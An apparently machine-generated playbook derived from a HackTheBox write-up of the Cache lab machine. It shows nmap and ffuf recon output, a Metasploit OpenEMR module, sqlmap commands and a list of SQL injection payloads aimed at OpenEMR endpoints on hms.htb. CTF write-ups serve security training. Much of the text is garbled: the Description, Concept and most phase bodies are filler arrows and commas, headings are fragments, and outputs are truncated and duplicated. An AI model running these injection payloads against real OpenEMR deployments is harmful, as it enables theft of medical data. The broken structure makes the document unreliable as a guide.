# Cache - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F17174765E6AB165`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Cache/cache-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Cache/cache-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

→ , → , → , , → , → , → , → → , → , → , → , → , → , , → , → , → , → , → → ,

## Concept

→ , → , → , , → , → , → , → → , → , → , → , → , → , , → , → , → , → , → → ,

## Objective

Reproduce the documented solution for Cache - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- scan:
- .
- That didn’t gave us new pages. In fact guessing was required to find another virtual host.
- So let’s see what exploits are also in [Metasploit][msf]:

## Tools

nmap, ffuf, sqlmap, python, file, john, git, docker

## Phases

### recon: scan:

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.021s latency).
Not shown: 65533 closed ports
PORT
STATE SERVICE VERSION
22/tcp open ssh
OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
2048 a9:2d:b2:a0:c4:57:e7:7c:35:2d:45:4d:db:80:8c:f1 (RSA)
|
256 bc:e4:16:3d:2a:59:a1:3a:6a:09:28:dd:36:10:38:08 (ECDSA)
|_ 256 57:d5:47:ee:07:ca:3a:c0:fd:9b:a8:7f:6b:4c:9d:7c (ED25519)
80/tcp open http
Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Cache
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Expected:** # Nmap 7.80 scan initiated Fri Jun 12 13:19:40 2020 as: nmap -sSVC -p- -oA nmap_full
{target_ip}
...
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jun 12 13:20:07 2020 -- 1 IP address (1 host up) scanned in 26.73 seconds

### analysis: .

→ , → , , → → ,

**Expected:** $ ffuf -u http://cache.htb/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -e .txt,.html
...
-fc 403
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.1.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://cache.htb/FUZZ
:: Wordlist
: FUZZ:
/home/noraj/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt
...
:: Extensions
: .txt .html
:: Follow redirects : true
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
:: Filter
: Response status: 403
________________________________________________
...
login.html
[Status: 200, Size: 2421, Words: 389, Lines: 106]
index.html
[Status: 200, Size: 8193, Words: 902, Lines: 339]
news.html
[Status: 200, Size: 7231, Words: 948, Lines: 100]
author.html
[Status: 200, Size: 1522, Words: 180, Lines: 68]
.
[Status: 200, Size: 8193, Words: 902, Lines: 339]
contactus.html
[Status: 200, Size: 2539, Words: 283, Lines: 148]
jquery
[Status: 200, Size: 951, Words: 65, Lines: 17

### analysis: That didn’t gave us new pages. In fact guessing was required to find another virtual host.

→ , → ,

**Expected:** $ ffuf -u http://{target_ip}/ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -H 'Host:
...
FUZZ.htb' -fs 8193
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\

### exploitation: So let’s see what exploits are also in [Metasploit][msf]:

→ ,

**Expected:** msf5 > search openemr
...
Matching Modules
================
...
# Name
Disclosure Date Rank
Check
Description

### analysis: The first one seems promising, let’s set it up:

→ , → ,

**Expected:** msf5 auxiliary(sqli/openemr/openemr_sqli_dump) > options
...
Module options (auxiliary/sqli/openemr/openemr_sqli_dump):
...
Name
Current Setting Required Description
----
--------------- -------- -----------
Proxies
no
A proxy chain of format
type:host:port[,type:host:port][...]
...
RHOSTS
{target_ip}
yes
The target host(s), range CIDR identifier, or hosts
file with syntax 'file:'
...
RPORT
80
yes
The target port (TCP)
SSL
false
no
Negotiate SSL/TLS for outgoing connections
TARGETURI /
yes
The base path to the OpenEMR installation
VHOST
hms.htb
no
HTTP server virtual host

### analysis: Fine, we can now fire [sqlmap][sqlmap], retrieve DBMS banner:

, → , →

**Expected:** $ sqlmap -u
'http://hms.htb/interface/forms/eye_mag/taskman.php?action=make_task&from_id=1&to_id=1&pid=1&doc_type=1&doc_id=1&enc=1'
...
-p enc -b --random-agent
...
___
__H__
___ ___[(]_____ ___ ___ {1.4.4#stable}
|_ -| . [.]
| .'| . |
|___|_ [,]_|_|_|__,| _|
|_|V...
|_|
http://sqlmap.org

### analysis: 2020-10-10

→ , → , → , , → , → , → , → → , → , → , → , → , → , , → , → , → , → , → → ,

**Expected:** [!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is
illegal. It is the end user's responsibility to obey all applicable local, state and
...
federal laws. Developers assume no liability and are not responsible for any misuse or
...
damage caused by this program
...
[*] starting @ 21:51:36 /2020-07-14/
...
[21:51:36] [INFO] fetched random HTTP User-Agent header value 'Opera/8.51 (X11; Linux i686; U;
en)' from file '/opt/sqlmap/data/txt/user-agents.txt'
...
[21:51:37] [INFO] testing connection to the target URL
you have not declared cookie(s), while server wants to set its own
('OpenEMR=b9g6um1rbhc...dmd5cln601'). Do you want to use those [Y/n] n
...
[21:52:08] [CRITICAL] previous heuristics detected that the target is protected by some kind
of WAF/IPS
...
[21:52:08] [INFO] testing if the target URL content is stable
[21:52:38] [CRITICAL] connection timed out to the target URL. sqlmap is going to retry the
request(s)
...
[21:54:08] [CRITICAL] connection timed out to the target URL
[21:54:08] [WARNING] target URL content is not stable (i.e. content differs). sqlmap will base
the page comparison on a sequence matcher. If no dynamic nor injectable

### analysis: dozen of SQLi are listed here.

→ , → , , → , → , → , → , → , → → ,

Documented artifact:
portal/find_appt_popup_user.php?catid=1' AND (SELECT 0FROM(SELECT
COUNT(*),CONCAT(@@VERSION,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY

**Expected:** x)a)-- -
...
portal/add_edit_event_user.php?eid=1 AND EXTRACTVALUE(0,CONCAT(0x5c,VERSION()))
...
GROUP BY x)a)-- -&category_name=POSTSEG
...
x)a)-- -&method=enable
...
interface/de_identification_forms/find_code_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search
...
interface/de_identification_forms/find_immunization_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search
...
interface/de_identification_forms/find_code_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search

### analysis: dozen of SQLi are listed here. (command 2)

→ , → , , → , → , → , → , → , → → ,

Documented artifact:
interface/forms/eye_mag/php/Anything_simple.php?display=i&encounter=1' AND (SELECT 0
FROM(SELECT COUNT(*),CONCAT(@@VERSION,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS

**Expected:** x)a)-- -
...
portal/add_edit_event_user.php?eid=1 AND EXTRACTVALUE(0,CONCAT(0x5c,VERSION()))
...
GROUP BY x)a)-- -&category_name=POSTSEG
...
x)a)-- -&method=enable
...
interface/de_identification_forms/find_code_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search
...
interface/de_identification_forms/find_immunization_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search
...
interface/de_identification_forms/find_code_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search

### analysis: dozen of SQLi are listed here. (command 3)

→ , → , , → , → , → , → , → , → → ,

Documented artifact:
interface/forms_admin/forms_admin.php?id=32' OR (SELECT 0 FROM(SELECT
COUNT(*),CONCAT(@@VERSION,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY

**Expected:** x)a)-- -
...
portal/add_edit_event_user.php?eid=1 AND EXTRACTVALUE(0,CONCAT(0x5c,VERSION()))
...
GROUP BY x)a)-- -&category_name=POSTSEG
...
x)a)-- -&method=enable
...
interface/de_identification_forms/find_code_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search
...
interface/de_identification_forms/find_immunization_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search
...
interface/de_identification_forms/find_code_popup.php?search_status=1&search_term=')+or+updatexml(null,concat(0x0a,version()),null)-
-+-&bn_search=Search

### analysis: email, this will set a valid cookie.

, → , →

**Expected:** $ sqlmap -u 'http://hms.htb/portal/add_edit_event_user.php?eid=1' -p eid --random-agent
--threads 10 --batch -b
...
$ sqlmap -u 'http://hms.htb/portal/find_appt_popup_user.php?catid=1' -p catid --random-agent
--threads 10 --batch -b

### analysis: option:

→ , → , , → , → , → , → , → → , → , → , → , , → , → , →

```python
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: eid (GET)
Type: boolean-based blind
Title: Boolean-based blind - Parameter replace (original value)
Payload: eid=(SELECT (CASE WHEN (8435=8435) THEN 1 ELSE (SELECT 1164 UNION SELECT 9741)
END))
```

**Expected:** $ sqlmap -u 'http://hms.htb/portal/add_edit_event_user.php?eid=1' -p eid --cookie
'OpenEMR=jcn4a7ce07kbngbo7r9rolttgu; PHPSESSID=fcfeq8h77phga1bs6b1cshh64e' --random-agent
...
--threads 10 --batch -b
...
___
__H__
___ ___[.]_____ ___ ___ {1.4.4#stable}
|_ -| . [,]
| .'| . |
|___|_ [)]_|_|_|__,| _|
|_|V...
|_|
http://sqlmap.org
...
[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is
illegal. It is the end user's responsibility to obey all applicable local, state and
...
federal laws. Developers assume no liability and are not responsible for any misuse or
...
damage caused by this program
...
[*] starting @ 23:28:23 /2020-07-14/
...
[23:28:23] [INFO] fetched random HTTP User-Agent header value 'Mozilla/5.0 (Windows NT 5.2)
AppleWebKit/535.1 (KHTML, like Gecko) Chrome/{target_ip} Safari/535.1' from file
...
'/opt/sqlmap/data/txt/user-agents.txt'
...
[23:28:23] [INFO] resuming back-end DBMS 'mysql'
[23:28:23] [INFO] testing connection to the target URL
[23:28:23] [WARNING] there is a DBMS error found in the HTTP response body which could
interfere with the results of the tests
...
Type: error-based
Title: MySQL >= 5.1 AND error-based - WHERE, HA

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Cache/cache-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Cache/cache-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
